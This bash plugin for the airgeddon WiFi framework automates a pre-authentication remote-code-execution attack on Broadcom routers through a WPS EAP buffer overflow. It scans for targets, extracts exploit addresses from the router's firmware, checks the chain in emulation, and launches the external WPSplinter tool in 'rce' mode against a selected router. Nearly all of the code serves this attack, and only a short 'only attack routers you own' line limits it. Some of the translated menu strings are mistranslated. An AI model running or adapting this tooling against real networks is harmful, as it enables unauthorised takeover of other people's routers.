#!/usr/bin/env bash
# shellcheck disable=SC2034,SC2154

###### GENERIC PLUGIN VARS ######

WPWPSPLINTER_PLUGIN_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" &> /dev/null && pwd)/"

plugin_name="WPSplinter - Broadcom WPS RCE"
plugin_description="Pre-authentication RCE over WiFi against Broadcom-based routers via WPS EAP fragment reassembly buffer overflow. Scans, profiles the router's firmware on the fly, verifies in emulation, then attacks."
plugin_author="skinnypuppy"

#Enabled 1 / Disabled 0 - Set this plugin as enabled - Default value 1
plugin_enabled=1

###### PLUGIN REQUIREMENTS ######

plugin_minimum_ag_affected_version="12.01"
plugin_maximum_ag_affected_version=""
plugin_distros_supported=("*")

#Path to WPSplinter.py (override with WPWPSPLINTER_TOOL env var)
WPWPSPLINTER_TOOL="${WPWPSPLINTER_TOOL:-/home/hacker/tools/wifi/WPSplinter/WPSplinter.py}"

#wpsplinter-ng tooling dir (profiler.py / emu_harness.py). Searched in this
#order: WPWPSPLINTER_NG_DIR, the plugin dir, then common clones.
WPWPSPLINTER_NG_DIR="${WPWPSPLINTER_NG_DIR:-}"

#Pre-existing profile to force (override with WPWPSPLINTER_PROFILE). If empty
#the plugin looks in its profiles/ dir or asks for the router's firmware.
WPWPSPLINTER_PROFILE="${WPWPSPLINTER_PROFILE:-}"

#Default mode: check (non-destructive). Use rce for exploitation, oracle for crash verification.
WPWPSPLINTER_MODE="${WPWPSPLINTER_MODE:-check}"

plugin_wpa3_menu_option_function="wpsplinter_option"
plugin_wpa3_menu_option_language_string="wpsplinter_menu_option"

###### FUNCTION HOOKING: PREHOOK ######

function wpsplinter_prehook_hookable_for_languages() {

	arr["ENGLISH","wpsplinter_menu_option"]="WPSplinter - Broadcom WPS RCE (scan/profile/attack)"
	arr["SPANISH","wpsplinter_menu_option"]="WPSplinter - RCE Broadcom WPS (escanear/perfil/atacar)"
	arr["FRENCH","wpsplinter_menu_option"]="\${pending_of_translation} WPSplinter - RCE Broadcom WPS (scanner/profiler/attaquer)"
	arr["CATALAN","wpsplinter_menu_option"]="\${pending_of_translation} WPSplinter - RCE Broadcom WPS (escanejar/perfilar/atacar)"
	arr["PORTUGUESE","wpsplinter_menu_option"]="\${pending_of_translation} WPSplinter - RCE Broadcom WPS (varrer/perfilar/atacar)"
	arr["RUSSIAN","wpsplinter_menu_option"]="\${pending_of_translation} WPSplinter - RCE Broadcom WPS (сканирование/профиль/атака)"
	arr["GREEK","wpsplinter_menu_option"]="\${pending_of_translation} WPSplinter - Broadcom WPS RCE (σαρωση/προφιλ/επιθεωση)"
	arr["ITALIAN","wpsplinter_menu_option"]="\${pending_of_translation} WPSplinter - RCE Broadcom WPS (scansione/profilo/attacco)"
	arr["POLISH","wpsplinter_menu_option"]="\${pending_of_translation} WPSplinter - RCE Broadcom WPS (skanowanie/profil/atak)"
	arr["GERMAN","wpsplinter_menu_option"]="WPSplinter - Broadcom WPS RCE (Scannen/Profil/Angriff)"
	arr["TURKISH","wpsplinter_menu_option"]="\${pending_of_translation} WPSplinter - Broadcom WPS RCE (tarama/profil/saldırı)"
	arr["ARABIC","wpsplinter_menu_option"]="\${pending_of_translation} WPSplinter - RCE واسع النطاق WPS Broadcom (فحص/ملف/هجوم)"
	arr["CHINESE","wpsplinter_menu_option"]="\${pending_of_translation} WPSplinter - Broadcom WPS RCE (扫描/画像/攻击)"

	wpa3_hints+=("wpsplinter_1")

	arr["ENGLISH","wpsplinter_1"]="Full workflow: scans for Broadcom WPS-enabled routers (WPSplinter analyze), then for the selected target either reuses a known wpsplinter-ng profile or asks you for the router's firmware image (the exact build it runs - download it from the vendor) and profiles it on the fly, verifies the exploit chain in Unicorn emulation, and finally launches check/rce against your target. Only attack routers you own."
	arr["SPANISH","wpsplinter_1"]="Flujo completo: escanea routers Broadcom con WPS (analyze de WPSplinter), y para el objetivo seleccionado reutiliza un perfil wpsplinter-ng conocido o pide la imagen de firmware del router (la compilación exacta que ejecuta - descárgala del fabricante), la perfila al vuelo, verifica la cadena de explotación en emulación Unicorn y lanza check/rce contra tu objetivo. Ataca solo routers que te pertenezcan."
	arr["FRENCH","wpsplinter_1"]="\${pending_of_translation} Flux complet : scanne les routeurs Broadcom avec WPS (analyze de WPSplinter), puis pour la cible sélectionnée réutilise un profil wpsplinter-ng connu ou demande l'image firmware du routeur (la build exacte), la profile à la volée, vérifie la chaîne d'exploitation en émulation Unicorn, puis lance check/rce. Attaquez uniquement vos propres routeurs."
	arr["GERMAN","wpsplinter_1"]="Vollständiger Ablauf: scannt nach Broadcom-Routern mit WPS (WPSplinter analyze), verwendet für das ausgewählte Ziel ein bekanntes wpsplinter-ng Profil oder fragt nach dem Firmware-Image des Routers (die exakte Build-Version - beim Hersteller herunterladen), profiliert es on-the-fly, verifiziert die Exploit-Kette in Unicorn-Emulation und startet check/rce. Greife nur eigene Router an."
	wpa3_hints+=("wpsplinter_2")

	arr["ENGLISH","wpsplinter_2"]="Requires: python3 + scapy (live tool), unicorn (emulation gate), and the wpsplinter-ng tooling (profiler.py/emu_harness.py - WPWPSPLINTER_NG_DIR). Without unicorn the emulation gate is skipped and only non-destructive check mode is offered. Firmware images are never searched on your drive automatically - the plugin prompts you for the path."
	arr["SPANISH","wpsplinter_2"]="Requiere: python3 + scapy (herramienta live), unicorn (puerta de emulación) y las herramientas wpsplinter-ng (profiler.py/emu_harness.py - WPWPSPLINTER_NG_DIR). Sin unicorn se omite la verificación y solo se ofrece el modo check no destructivo. Las imágenes de firmware nunca se buscan automáticamente en tu disco - el plugin te pide la ruta."
	arr["FRENCH","wpsplinter_2"]="\${pending_of_translation} Requiert : python3 + scapy (outil live), unicorn (porte d'émulation) et l'outillage wpsplinter-ng (profiler.py/emu_harness.py - WPWPSPLINTER_NG_DIR). Sans unicorn la vérification est ignorée et seul le mode check non destructif est proposé. Les images firmware ne sont jamais cherchées automatiquement sur votre disque - le plugin demande le chemin."
	arr["GERMAN","wpsplinter_2"]="Benötigt: python3 + scapy (Live-Tool), unicorn (Emulations-Gate) und das wpsplinter-ng Tooling (profiler.py/emu_harness.py - WPWPSPLINTER_NG_DIR). Ohne unicorn wird die Verifizierung übersprungen und nur der nichtzerstörerische Check-Modus angeboten. Firmware-Images werden nie automatisch auf der Platte gesucht - das Plugin fragt nach dem Pfad."
	wpa3_hints+=("wpsplinter_3")

	arr["ENGLISH","wpsplinter_3"]="The WPSplinter.py tool is missing. Please set WPWPSPLINTER_TOOL to the correct path or install WPSplinter from https://github.com/ricardojoserf/WPSplinter"
	arr["SPANISH","wpsplinter_3"]="La herramienta WPSplinter.py no se encuentra. Por favor, configure WPWPSPLINTER_TOOL a la ruta correcta o instale WPSplinter desde https://github.com/ricardojoserf/WPSplinter"
	arr["FRENCH","wpsplinter_3"]="\${pending_of_translation} L'outil WPSplinter.py est manquant. Veuillez définir WPWPSPLINTER_TOOL sur le chemin correct ou installer WPSplinter depuis https://github.com/ricardojoserf/WPSplinter"
	arr["GERMAN","wpsplinter_3"]="Das WPSplinter.py Tool fehlt. Bitte setze WPWPSPLINTER_TOOL auf den korrekten Pfad oder installiere WPSplinter von https://github.com/ricardojoserf/WPSplinter"
	wpa3_hints+=("wpsplinter_4")

	arr["ENGLISH","wpsplinter_4"]="scapy is required for WPSplinter. Install with the distro package (emerge dev-python/scapy / apt install python3-scapy)"
	arr["SPANISH","wpsplinter_4"]="scapy es requerido para WPSplinter. Instale con el paquete de la distribución (emerge dev-python/scapy / apt install python3-scapy)"
	arr["FRENCH","wpsplinter_4"]="\${pending_of_translation} scapy est requis pour WPSplinter. Installez avec le paquet de la distribution (emerge dev-python/scapy / apt install python3-scapy)"
	arr["GERMAN","wpsplinter_4"]="scapy wird für WPSplinter benötigt. Installation über das Distributionspaket (emerge dev-python/scapy / apt install python3-scapy)"
}

###### CUSTOM FUNCTIONS: VALIDATION ######

function wpsplinter_python3_validation() {
	if ! hash python3 2> /dev/null; then
		if ! hash python 2> /dev/null; then
			echo
			language_strings "${language}" "wpsplinter_2" "red"
			language_strings "${language}" 115 "read"
			return 1
		fi
	fi
	return 0
}

function wpsplinter_scapy_validation() {
	if ! python3 -c "from scapy.all import RadioTap, Dot11, Dot11Auth" 2>/dev/null; then
		echo
		language_strings "${language}" "wpsplinter_4" "red"
		language_strings "${language}" 115 "read"
		return 1
	fi
	return 0
}

function wpsplinter_tool_validation() {
	if [ ! -r "${WPWPSPLINTER_TOOL}" ]; then
		echo
		language_strings "${language}" "wpsplinter_3" "red"
		language_strings "${language}" 115 "read"
		return 1
	fi
	return 0
}

###### CUSTOM FUNCTIONS: TOOLING DISCOVERY ######

function wpsplinter_find_ng_dir() {
	debug_print
	local cand
	if [ -n "${WPWPSPLINTER_NG_DIR}" ] && [ -r "${WPWPSPLINTER_NG_DIR}/profiler.py" ]; then
		WPWPSPLINTER_NG_DIR="${WPWPSPLINTER_NG_DIR%/}"
		return 0
	fi
	for cand in \
		"${WPWPSPLINTER_PLUGIN_DIR}" \
		"${HOME}/tools/wifi/wpsplinter-ng" \
		"${HOME}/.airgeddon/plugins"; do
		if [ -r "${cand}/profiler.py" ] && [ -r "${cand}/emu_harness.py" ]; then
			WPWPSPLINTER_NG_DIR="${cand%/}"
			return 0
		fi
	done
	return 1
}

function wpsplinter_unicorn_validation() {
	python3 -c "import unicorn" 2>/dev/null
}

###### CUSTOM FUNCTIONS: PROFILE ACQUISITION ######

function wpsplinter_pick_existing_profile() {
	debug_print
	# explicit env override wins
	if [ -n "${WPWPSPLINTER_PROFILE}" ] && [ -r "${WPWPSPLINTER_PROFILE}" ]; then
		return 0
	fi
	local profiles_dir="${WPWPSPLINTER_NG_DIR}/profiles"
	[ -d "${profiles_dir}" ] || return 1
	local -a candidates=()
	local f
	for f in "${profiles_dir}"/*.json; do
		[ -e "${f}" ] || continue
		# only profiles already verified for this binary
		if grep -q '"status": "static-verified"' "${f}" 2>/dev/null; then
			candidates+=("${f}")
		fi
	done
	if [ ${#candidates[@]} -eq 0 ]; then return 1; fi
	if [ ${#candidates[@]} -eq 1 ]; then
		WPWPSPLINTER_PROFILE="${candidates[0]}"
		return 0
	fi
	echo -e "${yellow}[i] Available verified profiles:${normal}"
	local i=1
	for f in "${candidates[@]}"; do
		echo -e "    ${blue}[${i}]${normal} $(basename "${f}")"
		((i++))
	done
	echo -en "${yellow}[>] Select profile (1-${#candidates[@]}):${normal} "
	read -r choice
	if [[ ${choice} =~ ^[0-9]+$ ]] && [ "${choice}" -ge 1 ] && [ "${choice}" -le ${#candidates[@]} ]; then
		WPWPSPLINTER_PROFILE="${candidates[$((choice - 1))]}"
		return 0
	fi
	return 1
}

function wpsplinter_prompt_firmware() {
	echo
	echo -e "${yellow}[i] No verified profile exists for this router's firmware yet.${normal}"
	echo -e "${yellow}[i] Download the EXACT firmware build this router runs (vendor${normal}"
	echo -e "${yellow}    support site; version is on the web UI status page/label)${normal}"
	echo -e "${yellow}    - every exploit address is extracted from that image.${normal}"
	echo -en "${yellow}[>] Path to the firmware image (file or folder):${normal} "
	read -r WPWPSPLINTER_FIRMWARE
	if [ -z "${WPWPSPLINTER_FIRMWARE}" ] || [ ! -e "${WPWPSPLINTER_FIRMWARE}" ]; then
		echo -e "${red}[!] Path not found: ${WPWPSPLINTER_FIRMWARE}${normal}"
		language_strings "${language}" 115 "read"
		return 1
	fi
	return 0
}

function wpsplinter_build_profile() {
	debug_print
	local out_profile
	out_profile="${WPWPSPLINTER_NG_DIR}/profiles/$(basename -- "${WPWPSPLINTER_FIRMWARE}").json"
	mkdir -p "${WPWPSPLINTER_NG_DIR}/profiles"
	echo -e "${blue}[*] Profiling firmware (extracting exploit addresses)...${normal}"
	if ! python3 "${WPWPSPLINTER_NG_DIR}/profiler.py" "${WPWPSPLINTER_FIRMWARE}" -o "${out_profile}"; then
		echo -e "${red}[!] Profiling failed - firmware not recognized or wrong architecture.${normal}"
		language_strings "${language}" 115 "read"
		return 1
	fi
	if ! grep -q '"status": "static-verified"' "${out_profile}"; then
		echo -e "${red}[!] Profiler could not verify this firmware's layout (status below).${normal}"
		echo -e "${red}    A wrong profile crashes targets - refusing to attack with it.${normal}"
		grep -o '"status": "[a-z-]*"' "${out_profile}" | head -1
		language_strings "${language}" 115 "read"
		return 1
	fi
	WPWPSPLINTER_PROFILE="${out_profile}"
	echo -e "${green}[+] Profile created: ${out_profile}${normal}"
	return 0
}

function wpsplinter_verify_profile() {
	debug_print
	if ! wpsplinter_unicorn_validation; then
		echo -e "${yellow}[!] unicorn not installed - skipping emulation gate.${normal}"
		echo -e "${yellow}    Offering non-destructive check mode only.${normal}"
		WPWPSPLINTER_MODE="check"
		return 0
	fi
	echo -e "${blue}[*] Verifying exploit chain in emulation (Unicorn)...${normal}"
	local log
	log=$(python3 "${WPWPSPLINTER_NG_DIR}/emu_harness.py" "${WPWPSPLINTER_PROFILE}" 2>&1)
	echo "${log}" | tail -12
	if echo "${log}" | grep -q "EXPLOIT CHAIN EXECUTED UNDER EMULATION"; then
		echo -e "${green}[+] Emulation gate passed - profile verified against this firmware.${normal}"
		return 0
	fi
	echo -e "${red}[!] Emulation gate FAILED - the chain does not execute on this${normal}"
	echo -e "${red}    firmware's code. Refusing to attack. See output above.${normal}"
	language_strings "${language}" 115 "read"
	return 1
}

function wpsplinter_pick_mode() {
	echo
	echo -en "${yellow}[>] Attack mode - [1] check (non-destructive, default) [2] rce (exploit):${normal} "
	read -r choice
	case "${choice:-1}" in
		2) WPWPSPLINTER_MODE="rce" ;;
		*) WPWPSPLINTER_MODE="check" ;;
	esac
}

###### MENU ENTRY POINT ######

function wpsplinter_option() {
	debug_print
	get_aircrack_version

	if ! wpsplinter_python3_validation; then return 1; fi
	if ! wpsplinter_scapy_validation; then return 1; fi
	if ! wpsplinter_tool_validation; then return 1; fi
	if ! wpsplinter_find_ng_dir; then
		echo
		echo -e "${red}[!] wpsplinter-ng tooling not found (profiler.py + emu_harness.py).${normal}"
		echo -e "${red}    Clone https://github.com/skinnypuppy/wpsplinter-ng and${normal}"
		echo -e "${red}    point WPWPSPLINTER_NG_DIR at it.${normal}"
		language_strings "${language}" 115 "read"
		return 1
	fi

	if ! check_monitor_enabled "${interface}"; then
		echo
		language_strings "${language}" 14 "red"
		language_strings "${language}" 115 "read"
		return 1
	fi

	# step 1: find a target - run the WPS/Broadcom scan if none selected yet
	if [[ -z ${bssid} ]] || [[ -z ${essid} ]] || [[ -z ${channel} ]]; then
		echo
		echo -e "${blue}[*] No target selected yet - running WPSplinter analyze (scan${normal}"
		echo -e "${blue}    for Broadcom WPS-enabled routers). This can take a while.${normal}"
		iw dev "${interface}" set channel 1 > /dev/null 2>&1
		recalculate_windows_sizes
		manage_output "+j -bg \"#000000\" -fg \"#00BFFF\" -geometry ${g1_full_window} -T \"WPSplinter analyze\"" \
		"python3 ${WPWPSPLINTER_TOOL} -i ${interface} --mode analyze" \
		"WPSplinter analyze" "active"
		wait_for_process "python3 ${WPWPSPLINTER_TOOL} -i ${interface} --mode analyze" \
		"WPSplinter analyze"
		echo
		language_strings "${language}" 125 "yellow"
		language_strings "${language}" 115 "read"
		if ! explore_for_targets_option "WPA3"; then return 1; fi
		if [[ -z ${bssid} ]] || [[ -z ${essid} ]] || [[ -z ${channel} ]]; then
			return 1
		fi
	fi

	# step 2: profile - reuse a verified profile or build one from firmware
	if wpsplinter_pick_existing_profile; then
		echo -e "${green}[+] Using verified profile: $(basename -- "${WPWPSPLINTER_PROFILE}")${normal}"
	else
		if ! wpsplinter_prompt_firmware; then return 1; fi
		if ! wpsplinter_build_profile; then return 1; fi
	fi

	# step 3: emulation gate (skipped with a warning if unicorn is missing)
	if ! wpsplinter_verify_profile; then return 1; fi

	# step 4: choose mode and attack
	wpsplinter_pick_mode
	language_strings "${language}" "wpsplinter_1" "blue"
	echo
	exec_wpsplinter
}

function exec_wpsplinter() {
	debug_print
	local profile_args=""
	if [ -r "${WPWPSPLINTER_PROFILE}" ]; then
		profile_args="-p ${WPWPSPLINTER_PROFILE}"
	fi
	iw dev "${interface}" set channel "${channel}" > /dev/null 2>&1
	recalculate_windows_sizes
	manage_output "+j -bg \"#000000\" -fg \"#FF4500\" -geometry ${g1_topright_window} -T \"WPSplinter\"" \
	"python3 ${WPWPSPLINTER_TOOL} -i ${interface} -b ${bssid} --mode ${WPWPSPLINTER_MODE} ${profile_args}" \
	"WPSplinter - Broadcom WPS RCE" "active"

	if ! wait_for_process "python3 ${WPWPSPLINTER_TOOL} -i ${interface} -b ${bssid} --mode ${WPWPSPLINTER_MODE} ${profile_args}" \
	"WPSplinter - Broadcom WPS RCE"; then
		return 1
	fi
}
